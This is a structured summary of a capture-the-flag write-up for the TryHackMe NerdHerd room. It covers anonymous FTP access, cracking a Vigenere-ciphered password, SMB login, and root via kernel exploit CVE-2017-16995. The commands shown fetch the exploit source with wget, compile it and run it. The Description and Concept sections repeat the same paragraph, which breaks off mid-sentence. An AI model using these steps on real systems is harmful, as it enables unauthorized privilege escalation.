# NerdHerd

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-21FB8D864B96662C`
> Repository: munazzir/Tryhackme-Writeup
> Original path: NerdHerd.md
> Source: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/NerdHerd.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

write-up for room tryhackme room nerdherd. Start with Nmap scan FTP server is running which allow the anonymous users to login. login to FTP and download available files. cannot login to SMB because it require password. When we go though all the file we downloaded, can be notice this detail. we found the owner name, but it little suspicious maybe it can ciphered text, you can check what kind of cipher from here. Cipher Identifier for decipher Vigenere we need key, for now we don't have key so keep enumerate. There is website hosted in port 1337, when we inspect the webpage we there is video link when you go to that link you can see it play a song, keep listen to song the word "bird" keep coming so i though it might be the key. tried and not quiet right then tried "birdistheword" it decipher word correctly. Now we have password, this might give access to SMB so i tired so many users with

## Concept

write-up for room tryhackme room nerdherd. Start with Nmap scan FTP server is running which allow the anonymous users to login. login to FTP and download available files. cannot login to SMB because it require password. When we go though all the file we downloaded, can be notice this detail. we found the owner name, but it little suspicious maybe it can ciphered text, you can check what kind of cipher from here. Cipher Identifier for decipher Vigenere we need key, for now we don't have key so keep enumerate. There is website hosted in port 1337, when we inspect the webpage we there is video link when you go to that link you can see it play a song, keep listen to song the word "bird" keep coming so i though it might be the key. tried and not quiet right then tried "birdistheword" it decipher word correctly. Now we have password, this might give access to SMB so i tired so many users with

## Objective

Reproduce the documented solution for NerdHerd and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Privilege Escalation

## Tools

nmap, wget, file, smbclient

## Phases

### privilege_escalation: Privilege Escalation

commands to run when login into machine. uname -a sudo -l id find / -user root -perm /4000 2>/dev/null linpeas.sh when we enumerating we find the kernel version is vulnerable. CVE-2017-16995 download to local PC and upload to VM in /tmp folder Finally Root. Happy Hacking!!

```bash
wget http://$IP/45010.c

gcc 45010.c -o exploit

chmod +x exploit

./exploit
```

## Source

- Repository: `munazzir/Tryhackme-Writeup`
- Path: `NerdHerd.md`
- Commit: `f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e`
- URL: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/NerdHerd.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
